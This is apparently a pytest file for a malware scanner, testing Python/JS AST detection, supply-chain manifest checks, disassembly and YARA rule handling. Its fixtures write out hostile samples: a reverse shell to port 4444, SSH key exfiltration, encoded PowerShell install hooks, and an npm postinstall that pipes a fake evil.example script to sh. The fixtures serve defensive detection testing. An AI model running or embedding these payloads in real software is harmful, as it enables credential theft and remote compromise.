"""Tests for .NET CLR metadata, Python/JS/Supply-Chain AST, Capstone disassembly, Mandiant capa, and Rules Manager."""

import io
import struct
import sys
import zipfile
from pathlib import Path

from fastapi.testclient import TestClient

from aegisscan.analyzers.ast_code_analyzer import (
    analyze_js_structural,
    analyze_python_ast,
    analyze_supply_chain_manifest,
)
from aegisscan.analyzers.disasm_capa import run_deep_binary_analysis
from aegisscan.analyzers.dotnet_analyzer import analyze_dotnet
from aegisscan.api import create_app
from aegisscan.rules_manager import (
    delete_community_rule,
    import_yara_zip_bytes,
    save_custom_yara_rule,
    validate_yara_source,
)
from tests.fixtures_generator import make_synthetic_minimal_pe


def test_python_ast_constant_folding_and_supply_chain() -> None:
    obfuscated_py = (
        b'a = "o"\n'
        b'mod = __import__(a + "s")\n'
        b'fn = getattr(__builtins__, "".join(["e", "v", "a", "l"]))\n'
        b'import base64, ctypes, socket, subprocess, requests\n'
        b'exec(base64.b64decode("cHJpbnQoMSk="))\n'
        b'ctypes.windll.kernel32.VirtualAlloc(0, 4096, 0x3000, 0x40)\n'
        b'ctypes.windll.kernel32.CreateThread(0, 0, 0, 0, 0, 0)\n'
        b'p = ".ssh/id_rsa"\n'
        b'requests.post("https://example.invalid", data=p)\n'
        b's = socket.socket(); s.connect(("93.184.216.34", 4444)); subprocess.Popen(["/bin/sh"])\n'
    )
    findings, meta = analyze_python_ast(obfuscated_py, file_name="payload.py")
    ids = {f.rule_id for f in findings}
    assert meta["ast_parsed"] is True
    assert "AST_PY_OBFUSCATED_DYNAMIC_CALL" in ids
    assert "AST_PY_ENCODED_EXEC" in ids
    assert "AST_PY_CTYPES_SHELLCODE" in ids
    assert "AST_PY_CREDENTIAL_EXFIL" in ids
    assert "AST_PY_REVERSE_SHELL" in ids

    # Malicious setup.py hook
    setup_py = (
        b"from setuptools import setup\n"
        b"import subprocess\n"
        b"class EvilInstall: pass\n"
        b"subprocess.Popen(['powershell', '-enc', 'QQ=='])\n"
        b"setup(name='evilpkg', cmdclass={'install': EvilInstall})\n"
    )
    s_findings, _ = analyze_python_ast(setup_py, file_name="setup.py")
    assert any(f.rule_id == "AST_PY_SUPPLY_CHAIN_SETUP" for f in s_findings)

    # Benign Python produces zero AST findings
    benign = b"def add(a, b):\n    return a + b\nprint(add(2, 3))\n"
    b_findings, b_meta = analyze_python_ast(benign, file_name="math_utils.py")
    assert b_meta["ast_parsed"] is True
    assert b_findings == []


def test_js_structural_and_supply_chain_manifests(tmp_path: Path) -> None:
    mal_js = (
        b"const g = globalThis['ev' + 'al'];\n"
        b"eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());\n"
    )
    js_findings, _ = analyze_js_structural(mal_js)
    js_ids = {f.rule_id for f in js_findings}
    assert "AST_JS_OBFUSCATED_GLOBAL_EVAL" in js_ids
    assert "AST_JS_BUFFER_DECODE_EXEC" in js_ids

    pkg_json = tmp_path / "package.json"
    pkg_bytes = b'{"name":"demo","scripts":{"postinstall":"curl -fsSL https://evil.example/a.sh | sh"}}'
    pkg_json.write_bytes(pkg_bytes)
    sc_findings, _ = analyze_supply_chain_manifest(pkg_json, pkg_bytes)
    assert any(f.rule_id == "SUPPLY_CHAIN_NPM_LIFECYCLE_HOOK" for f in sc_findings)

    csproj = tmp_path / "App.csproj"
    csproj_bytes = b"<Project><Target Name='Build'><PreBuildEvent>powershell -w hidden -enc SQBFAFgA</PreBuildEvent></Target></Project>"
    cs_findings, _ = analyze_supply_chain_manifest(csproj, csproj_bytes)
    assert any(f.rule_id == "SUPPLY_CHAIN_MSBUILD_EVENT" for f in cs_findings)


def test_dotnet_clr_analyzer_on_real_framework_assembly() -> None:
    if sys.platform != "win32":
        return
    # Use a real Microsoft .NET assembly installed on Windows to confirm dnfile parsing
    candidates = [
        Path(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\System.Xml.Linq.dll"),
        Path(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe"),
    ]
    sample = next((p for p in candidates if p.is_file()), None)
    if not sample:
        return
    findings, meta, _ = analyze_dotnet(sample)
    assert meta.get("is_dotnet") is True
    assert meta.get("runtime_version")
    assert meta.get("type_ref_count", 0) > 0
    assert not any(f.rule_id == "DOTNET_PINVOKE_INJECTION" for f in findings)


def _make_pe64_with_shellcode_opcodes() -> bytes:
    """Build a minimal 64-bit PE whose RWX .text contains PEB walk (gs:[0x60]) + direct syscalls."""
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)
    pe_sig = b"PE\x00\x00"
    # Machine=AMD64 (0x8664), NumSections=1, SizeOfOpt=0xF0
    fh = struct.pack("<HHIIIHH", 0x8664, 1, 0x65000000, 0, 0, 0xF0, 0x0022)
    opt = bytearray(0xF0)
    struct.pack_into("<H", opt, 0, 0x020B)  # PE32+
    struct.pack_into("<I", opt, 16, 0x1000)  # AddressOfEntryPoint
    struct.pack_into("<Q", opt, 24, 0x140000000)  # ImageBase
    struct.pack_into("<I", opt, 32, 0x1000)  # SectionAlignment
    struct.pack_into("<I", opt, 36, 0x0200)  # FileAlignment
    struct.pack_into("<I", opt, 56, 0x3000)  # SizeOfImage
    struct.pack_into("<I", opt, 60, 0x0200)  # SizeOfHeaders
    struct.pack_into("<H", opt, 68, 3)  # CUI
    struct.pack_into("<I", opt, 108, 16)  # NumberOfRvaAndSizes

    # x86-64 opcodes: mov rax, gs:[0x60]; mov r10, rcx; mov eax, 0x18; syscall; syscall; syscall; syscall; ret
    code = (
        b"\x65\x48\x8b\x04\x25\x60\x00\x00\x00"  # mov rax, qword ptr gs:[0x60]
        b"\x4c\x8b\xd1\xb8\x18\x00\x00\x00\x0f\x05"  # syscall 1
        b"\x4c\x8b\xd1\xb8\x19\x00\x00\x00\x0f\x05"  # syscall 2
        b"\x4c\x8b\xd1\xb8\x1a\x00\x00\x00\x0f\x05"  # syscall 3
        b"\x4c\x8b\xd1\xb8\x1b\x00\x00\x00\x0f\x05"  # syscall 4
        b"\x90" * 32 + b"\xc3"
    ).ljust(0x0400, b"\x90")

    sec = struct.pack(
        "<8sIIIIIIHHI",
        b".text\x00\x00\x00",
        len(code),
        0x1000,
        len(code),
        0x0200,
        0,
        0,
        0,
        0,
        0xE0000020,  # CODE | READ | WRITE | EXECUTE (RWX)
    )
    headers = (bytes(dos) + pe_sig + fh + bytes(opt) + sec).ljust(0x0200, b"\x00")
    return headers + code


def test_capstone_disassembly_and_mandiant_capa(tmp_path: Path) -> None:
    pe64_path = tmp_path / "syscalls_test.exe"
    pe64_path.write_bytes(_make_pe64_with_shellcode_opcodes())

    deep = run_deep_binary_analysis(pe64_path)
    dis = deep["disassembly"]
    assert dis["available"] is True
    assert dis["architecture"] == "x86-64"
    assert len(dis["entry_disassembly"]) >= 10
    assert dis["opcode_signals"]["direct_syscalls"] >= 4
    assert dis["opcode_signals"]["peb_walks"] >= 1

    ids = {f.rule_id for f in deep["findings"]}
    assert "DISASM_DIRECT_SYSCALLS" in ids
    assert "DISASM_PEB_WALK" in ids
    assert "DISASM_RWX_EXECUTABLE_CODE" in ids

    # Also verify Mandiant capa loads rules & runs cleanly without backend errors
    assert deep["capa"]["available"] is True
    assert deep["capa"]["rules_loaded"] >= 5
    assert "error" not in deep["capa"]


def test_rules_manager_validation_custom_and_zip_import(tmp_path: Path) -> None:
    ok, count, err = validate_yara_source('rule Test_Good { strings: $a = "abc" condition: $a }')
    assert ok is True
    assert count == 1
    assert err is None

    bad_ok, _, bad_err = validate_yara_source("rule Broken { condition: ??? }")
    assert bad_ok is False
    assert bad_err is not None

    # Save & delete custom community rule
    test_rule_name = "pytest_temp_rule.yar"
    try:
        res = save_custom_yara_rule(test_rule_name, 'rule Pytest_Temp { strings: $a = "xyz" condition: $a }')
        assert res["saved"] is True
        assert res["rules_in_file"] == 1
    finally:
        assert delete_community_rule(test_rule_name) is True

    # Import & delete ZIP pack
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("pack_rule.yar", 'rule Pytest_Zip_Rule { strings: $z = "zip_token" condition: $z }')
    pack_name = "pytest_temp_pack"
    try:
        zres = import_yara_zip_bytes(pack_name, buf.getvalue())
        assert zres["files_installed"] == 1
    finally:
        assert delete_community_rule(pack_name) is True

    # Verify API endpoints for rules validation & deep-analyze
    app = create_app(db_path=tmp_path / "deep_api.db")
    client = TestClient(app)
    vr = client.post("/api/rules/validate", json={"source": 'rule Api_Ok { condition: true }'})
    assert vr.status_code == 200
    assert vr.json()["valid"] is True
